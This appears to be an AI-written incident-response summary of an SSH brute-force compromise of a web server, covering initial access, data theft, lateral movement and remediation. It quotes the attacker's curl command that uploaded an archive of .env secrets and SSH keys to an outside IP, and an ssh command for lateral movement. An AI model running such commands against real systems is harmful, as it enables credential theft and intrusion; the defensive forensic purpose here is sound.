## Summary: Ubuntu Web Server (web01) Compromise Analysis

I found **confirmed evidence of a successful SSH compromise with data exfiltration**. Here are the findings:

### **What Happened**

**Initial Access: Brute Force → Successful Compromise**
- **IP 198.51.100.147** conducted 46 password brute-force attempts against the **deploy** account (Apr 13, 02:03-02:13 UTC)
- **Confidence: CONFIRMED ✓ verified** — Auth log shows all 46 failed attempts
- Attacker succeeded at **02:13:22** using password authentication (line 271 of auth.log)

### **Data Exfiltration: YES**

**What was taken:**
1. **Application secrets** — `/var/www/shop/.env` (database credentials, API keys)
2. **Application configuration** — `/var/www/shop/config` 
3. **SSH private keys** — `/home/deploy/.ssh` (deploy's authentication material)

**How it was taken:**
- Attacker compressed all three into `/tmp/.c.tgz`
- Uploaded via `curl -T /tmp/.c.tgz http://198.51.100.147:8000/u` to attacker-controlled server
- **Confidence: CONFIRMED** — Bash history shows exact tar and curl commands executed

### **Lateral Movement: YES**

- Attacker used stolen SSH keys to access another internal host at **10.20.0.31**
- Command: `ssh -o StrictHostKeyChecking=no -i ~/.ssh/id_ed25519 deploy@10.20.0.31 'hostname; id'`
- **Confidence: INFERENCE** — Evidence is clear but we can't verify if the connection succeeded

### **Persistence: NO**

- No backdoor accounts created
- No cron jobs, systemd units, or SSH keys added for long-term access
- Attacker appears to have been opportunistic rather than establishing persistent presence

### **Verdict**

This is a **high-confidence compromise with confirmed data theft**. The attacker stole application credentials, secrets, and SSH keys — meaning they can:
- Access your database directly
- Impersonate the deploy user on other systems
- Potentially access your SaaS/API integrations

Immediate remediation required: rotate all credentials in .env files, regenerate SSH keys, audit access on systems 10.20.0.31 and other hosts in that subnet.